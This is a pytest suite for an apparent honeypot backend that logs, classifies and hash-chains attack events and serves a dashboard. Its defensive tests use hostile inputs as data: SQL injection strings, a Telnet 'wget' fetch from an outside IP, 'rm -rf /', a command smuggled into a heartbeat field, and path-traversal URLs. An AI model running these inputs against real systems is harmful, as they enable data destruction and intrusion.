"""HTTP-level tests. Every test runs against the dependency-free server and,
when FastAPI is installed, against the FastAPI app as well."""
import sqlite3
import threading

import pytest
import requests

from backend.config import Settings
from tests.conftest import Api, make_event, start_server


def post_event(api, **overrides):
    response = api.post("/attacks", json=make_event(**overrides))
    assert response.status_code == 201, response.text
    return response.json()


def test_health_ready_and_root(api):
    assert api.get("/health").json() == {"status": "healthy"}
    ready = api.get("/ready")
    assert ready.status_code == 200 and ready.json()["status"] == "ready"
    assert api.get("/").json()["status"] == "online"


def test_ingest_returns_classified_event_with_block(api):
    body = post_event(api, endpoint="/admin/login", method="POST",
                      payload="username=admin&password=x' OR '1'='1")
    assert body["id"] == 1 and len(body["event_uid"]) == 36
    assert body["attack_type"] == "sql_injection_attempt"
    assert (body["risk_score"], body["severity"]) == (80, "high")
    assert body["rule_ids"] == ["HG-SQL-001", "HG-CRED-001", "HG-HTTP-PATH-001"]
    assert len(body["block_hash"]) == 64
    assert body["timestamp"] == body["received_at"] and body["received_at"].endswith("Z")
    assert body["duplicate"] is False

    detail = api.get("/attacks/1").json()
    assert detail["block"]["block_index"] == 1
    assert detail["block"]["block_hash"] == body["block_hash"]
    assert detail["integrity"]["valid"] is True


def test_all_three_protocols_share_one_schema(api):
    post_event(api, protocol="http", service="HTTP", endpoint="/login")
    post_event(api, protocol="TELNET", service="telnet", endpoint="telnet/login",
               method="LOGIN", payload="attempt=1&result=rejected&username=root&password_len=4")
    post_event(api, protocol="MQTT", service="mqtt", endpoint="#",
               method="SUBSCRIBE", payload="filters=#")
    page = api.get("/attacks").json()
    assert page["total"] == 3
    assert [e["protocol"] for e in page["items"]] == ["MQTT", "TELNET", "HTTP"]
    assert [e["service"] for e in page["items"]] == ["mqtt", "telnet", "http"]
    keys = {frozenset(e) for e in page["items"]}
    assert len(keys) == 1
    assert [e["attack_type"] for e in page["items"]] == [
        "mqtt_wildcard_subscription", "credential_attempt",
        "suspicious_login_activity"]


@pytest.mark.parametrize("change,field", [
    ({"source_ip": "not-an-ip"}, "source_ip"),
    ({"source_ip": "999.1.1.1"}, "source_ip"),
    ({"node_id": ""}, "node_id"),
    ({"node_id": "x" * 101}, "node_id"),
    ({"node_id": "bad id!"}, "node_id"),
    ({"protocol": "HT TP"}, "protocol"),
    ({"method": "G" * 21}, "method"),
    ({"endpoint": "/" + "a" * 255}, "endpoint"),
    ({"payload": "p" * 4097}, "payload"),
    ({"payload": "nul\x00byte"}, "payload"),
    ({"payload": 12345}, "payload"),
    ({"event_id": "has space"}, "event_id"),
    ({"unexpected": "field"}, "unexpected"),
])
def test_invalid_events_rejected_with_field_detail(api, change, field):
    response = api.post("/attacks", json=make_event(**change))
    assert response.status_code == 422, response.text
    error = response.json()["error"]
    assert error["code"] == "validation_error"
    assert any(d["field"] == field for d in error["details"]), error
    assert api.get("/attacks").json()["total"] == 0


def test_missing_required_field_rejected(api):
    event = make_event()
    del event["source_ip"]
    response = api.post("/attacks", json=event)
    assert response.status_code == 422
    assert response.json()["error"]["details"][0]["field"] == "source_ip"


def test_malformed_json_and_non_object_bodies(api):
    headers = {"Content-Type": "application/json"}
    bad = api.post("/attacks", data=b'{"node_id": ', headers=headers)
    assert bad.status_code == 400
    assert bad.json()["error"]["code"] == "invalid_json"
    listy = api.post("/attacks", data=b'[1, 2]', headers=headers)
    assert listy.status_code == 422
    assert api.post("/attacks", data=b"\xff\xfe", headers=headers).status_code == 400
    assert api.get("/blockchain/verify").json()["total_events"] == 0


def test_oversized_body_rejected(api):
    response = api.post("/attacks", data=b"x" * 20000,
                        headers={"Content-Type": "application/json"})
    assert response.status_code == 413
    assert response.json()["error"]["code"] == "payload_too_large"


def test_unknown_routes_and_methods(api):
    assert api.get("/nope").status_code == 404
    assert api.get("/attacks/999").status_code == 404
    assert api.get("/attacks/999").json()["error"]["code"] == "not_found"
    assert requests.delete(api.base + "/attacks", timeout=5).status_code == 405


def test_duplicate_delivery_is_idempotent(api):
    event = make_event(event_id="a1b2c3d4-7", payload="once")
    first = api.post("/attacks", json=event)
    again = api.post("/attacks", json=event)
    assert (first.status_code, again.status_code) == (201, 200)
    assert again.json()["id"] == first.json()["id"]
    assert again.json()["duplicate"] is True
    assert api.get("/attacks").json()["total"] == 1


def test_filtering_and_pagination(api):
    for i in range(7):
        post_event(api, source_ip=f"203.0.113.{i + 1}", endpoint=f"/page{i}")
    post_event(api, protocol="TELNET", service="telnet", method="COMMAND",
               endpoint="telnet/command", payload="wget http://198.51.100.9/x")
    post_event(api, protocol="MQTT", service="mqtt", method="PUBLISH",
               endpoint="home/door", payload="qos=0&data=100%_open")

    page = api.get("/attacks", params={"limit": 3}).json()
    assert (page["total"], page["limit"], page["skip"]) == (9, 3, 0)
    assert [e["id"] for e in page["items"]] == [9, 8, 7]
    page2 = api.get("/attacks", params={"limit": 3, "skip": 3}).json()
    assert [e["id"] for e in page2["items"]] == [6, 5, 4]
    assert api.get("/attacks", params={"skip": 50}).json()["items"] == []

    def ids(**params):
        return [e["id"] for e in api.get("/attacks", params=params).json()["items"]]

    assert ids(protocol="telnet") == [8]
    assert ids(service="mqtt") == [9]
    assert ids(severity="critical") == [8]
    assert ids(min_risk=90) == [8]
    assert ids(attack_type="command_injection_attempt") == [8]
    assert ids(source_ip="203.0.113.3") == [3]
    assert ids(q="page4") == [5]
    assert ids(q="100%_open") == [9]            # LIKE wildcards are literal
    assert ids(q="%") == [9]
    assert ids(since="2100-01-01T00:00:00Z") == []
    assert len(ids(since="2020-01-01T00:00:00Z", until="2100-01-01T00:00:00+05:30")) == 9
    assert ids(protocol="MQTT", min_risk=50) == []


@pytest.mark.parametrize("params", [
    {"limit": 0}, {"limit": 501}, {"skip": -1}, {"min_risk": 101},
    {"severity": "extreme"}, {"since": "yesterday"}, {"limit": "ten"},
    {"bogus": "1"},
])
def test_invalid_query_parameters_rejected(api, params):
    response = api.get("/attacks", params=params)
    assert response.status_code == 422, response.text
    assert response.json()["error"]["code"] == "validation_error"


def test_sql_injection_in_filters_is_inert(api):
    post_event(api)
    for value in ("' OR 1=1 --", "x'; DROP TABLE events; --"):
        assert api.get("/attacks", params={"attack_type": value}).json()["total"] == 0
        assert api.get("/attacks", params={"q": value}).json()["total"] == 0
    assert api.get("/attacks").json()["total"] == 1


def test_dashboard_endpoints_reflect_stored_events(api):
    empty = api.get("/dashboard/stats").json()
    assert empty["total_attacks"] == 0 and empty["blockchain_valid"] is True
    assert empty["total_blocks"] == 1 and empty["last_event_at"] is None
    assert api.get("/dashboard/recent-attacks").json() == []
    assert api.get("/dashboard/attack-timeline").json() == []

    post_event(api, endpoint="/admin")                                   # 40
    post_event(api, payload="q=1 UNION SELECT a FROM b")                 # 80
    post_event(api, protocol="TELNET", service="telnet", method="COMMAND",
               endpoint="telnet/command", payload="rm -rf /")           # 90
    post_event(api, protocol="MQTT", service="mqtt", method="TCP",
               endpoint="mqtt/connection", payload="reason=no_data")    # 10

    stats = api.get("/dashboard/stats").json()
    assert stats["total_attacks"] == 4 and stats["high_risk_attacks"] == 2
    assert stats["average_risk_score"] == 55.0 and stats["total_blocks"] == 5
    assert stats["blockchain_valid"] is True and stats["integrity_failures"] == 0

    assert api.get("/dashboard/protocols").json() == [
        {"protocol": "HTTP", "count": 2}, {"protocol": "MQTT", "count": 1},
        {"protocol": "TELNET", "count": 1}]
    types = {t["attack_type"]: t["count"]
             for t in api.get("/dashboard/attack-types").json()}
    assert types == {"suspicious_login_activity": 1, "sql_injection_attempt": 1,
                     "command_injection_attempt": 1, "connection_probe": 1}
    assert api.get("/dashboard/risk-distribution").json() == {
        "low": 1, "medium": 1, "high": 2}
    assert api.get("/dashboard/severity-distribution").json() == {
        "low": 1, "medium": 1, "high": 1, "critical": 1}
    recent = api.get("/dashboard/recent-attacks", params={"limit": 2}).json()
    assert [e["id"] for e in recent] == [4, 3]
    timeline = api.get("/dashboard/attack-timeline").json()
    assert len(timeline) == 1 and timeline[0]["count"] == 4
    hourly = api.get("/dashboard/attack-timeline", params={"bucket": "hour"}).json()
    assert hourly[0]["date"].endswith(":00Z")
    top = api.get("/dashboard/top-sources").json()
    assert top[0] == {"source_ip": "203.0.113.5", "count": 4, "max_risk": 90,
                      "last_seen": stats["last_event_at"]}
    assert api.get("/dashboard/recent-attacks", params={"limit": 1000}).status_code == 422


def test_heartbeat_drives_system_status(api):
    status = api.get("/dashboard/status").json()
    assert status["backend"]["status"] == "online" and status["nodes"] == []
    assert [s["protocol"] for s in status["services"]] == ["HTTP", "TELNET", "MQTT"]
    assert not any(s["reported_enabled"] for s in status["services"])

    beat = {"node_id": "HONEYGUARD-ESP32-01", "uptime_s": 120,
            "ip": "192.168.4.20", "services": "http,telnet,mqtt",
            "dropped_events": 0, "firmware": "2.0.0"}
    assert api.post("/nodes/heartbeat", json=beat).status_code == 200
    beat["uptime_s"] = 180
    assert api.post("/nodes/heartbeat", json=beat).status_code == 200

    status = api.get("/dashboard/status").json()
    assert len(status["nodes"]) == 1
    node = status["nodes"][0]
    assert node["online"] is True and node["uptime_s"] == 180
    assert all(s["reported_enabled"] for s in status["services"])
    assert api.get("/nodes").json()[0]["node_id"] == "HONEYGUARD-ESP32-01"
    # heartbeats are status, not evidence: nothing is added to the chain
    assert api.get("/blockchain/verify").json()["total_blocks"] == 1

    bad = dict(beat, services="http;rm -rf")
    assert api.post("/nodes/heartbeat", json=bad).status_code == 422


def test_verify_endpoint_reports_tampering_in_detail(api, settings):
    for i in range(3):
        post_event(api, payload=f"p{i}")
    ok = api.get("/blockchain/verify").json()
    assert ok["valid"] is True and ok["message"] == "Hash chain integrity verified"
    assert (ok["total_events"], ok["total_blocks"]) == (3, 4)
    assert ok["hash_algorithm"] == "SHA-256" and ok["canonicalization"] == "HG-CANON-1"
    assert ok["failures"] == []

    conn = sqlite3.connect(settings.db_path)
    conn.execute("UPDATE events SET source_ip='10.9.9.9' WHERE id=2")
    conn.commit()
    conn.close()

    bad = api.get("/blockchain/verify").json()
    assert bad["valid"] is False
    assert bad["failures"] == [{
        "code": "EVENT_CONTENT_MISMATCH",
        "message": "stored event differs from the content committed in its block",
        "block_index": 2, "event_id": 2}]
    assert api.get("/attacks/2").json()["integrity"]["valid"] is False
    assert api.get("/dashboard/stats").json()["blockchain_valid"] is False


def test_blocks_and_checkpoints(api):
    for i in range(3):
        post_event(api, payload=f"p{i}")
    page = api.get("/blockchain/blocks", params={"skip": 1, "limit": 2}).json()
    assert page["total"] == 4
    assert [b["block_index"] for b in page["items"]] == [1, 2]
    assert set(page["items"][0]) == {"block_index", "event_id", "event_hash",
                                     "previous_hash", "created_at", "block_hash"}
    assert api.get("/blockchain/checkpoints").json() == []
    created = api.post("/blockchain/checkpoint")
    assert created.status_code == 201 and created.json()["block_index"] == 3
    assert len(api.get("/blockchain/checkpoints").json()) == 1
    assert api.get("/blockchain/verify").json()["checkpoints_checked"] == 1


def test_detection_rules_endpoint(api):
    body = api.get("/detection/rules").json()
    assert len(body["rules"]) == 13
    assert body["thresholds"]["brute_force"] == {"count": 5, "window_s": 60}


def test_concurrent_http_submissions(api):
    errors = []

    def worker(n):
        try:
            for i in range(10):
                r = api.post("/attacks", json=make_event(
                    payload=f"w{n}-{i}", event_id=f"w{n}-{i}"))
                assert r.status_code == 201, r.text
        except Exception as exc:                             # noqa: BLE001
            errors.append(exc)

    pool = [threading.Thread(target=worker, args=(n,)) for n in range(6)]
    for t in pool:
        t.start()
    for t in pool:
        t.join()
    assert errors == []
    verdict = api.get("/blockchain/verify").json()
    assert verdict["valid"] and verdict["total_events"] == 60


def test_security_headers_and_dashboard_files_served(api):
    page = api.get("/ui/")
    assert page.status_code == 200 and "HONEYGUARD" in page.text
    assert page.headers["X-Content-Type-Options"] == "nosniff"
    assert "default-src 'self'" in page.headers["Content-Security-Policy"]
    assert api.get("/ui/js/dashboard.js").status_code == 200
    assert api.get("/ui/../backend/config.py").status_code == 404
    assert api.get("/ui/%2e%2e/%2e%2e/requirements.txt").status_code == 404
    assert api.get("/health").headers["X-Content-Type-Options"] == "nosniff"


@pytest.fixture(params=["lite", "fastapi"])
def secured(request, tmp_path):
    settings = Settings(db_path=str(tmp_path / "s.db"), checkpoint_every=0,
                        device_token="device-secret", admin_token="admin-secret",
                        cors_origins=("http://lab.example",))
    base, stop = start_server(request.param, settings)
    yield Api(base, request.param)
    stop()


def test_device_token_required_for_submission(secured):
    event = make_event()
    assert secured.post("/attacks", json=event).status_code == 401
    wrong = secured.post("/attacks", json=event,
                         headers={"X-Device-Token": "guess"})
    assert wrong.status_code == 401
    assert wrong.json()["error"]["code"] == "unauthorized"
    # the admin token is not a device token
    assert secured.post("/attacks", json=event, headers={
        "X-Device-Token": "admin-secret"}).status_code == 401
    ok = secured.post("/attacks", json=event,
                      headers={"X-Device-Token": "device-secret"})
    assert ok.status_code == 201
    assert secured.post("/nodes/heartbeat", json={
        "node_id": "n", "uptime_s": 1}).status_code == 401


def test_admin_token_required_for_reading(secured):
    admin = {"Authorization": "Bearer admin-secret"}
    for path in ("/attacks", "/attacks/1", "/dashboard/stats",
                 "/dashboard/status", "/blockchain/verify",
                 "/blockchain/blocks", "/nodes", "/detection/rules"):
        assert secured.get(path).status_code == 401, path
        assert secured.get(path, headers={
            "Authorization": "Bearer device-secret"}).status_code == 401, path
    assert secured.get("/attacks", headers=admin).status_code == 200
    assert secured.post("/blockchain/checkpoint").status_code == 401
    assert secured.post("/blockchain/checkpoint", headers=admin).status_code == 201
    # liveness and the static dashboard shell stay reachable
    assert secured.get("/health").status_code == 200
    assert secured.get("/ui/").status_code == 200


def test_cors_only_for_configured_origins(secured):
    allowed = secured.get("/health", headers={"Origin": "http://lab.example"})
    assert allowed.headers.get("Access-Control-Allow-Origin") == "http://lab.example"
    denied = secured.get("/health", headers={"Origin": "http://evil.example"})
    assert "Access-Control-Allow-Origin" not in denied.headers
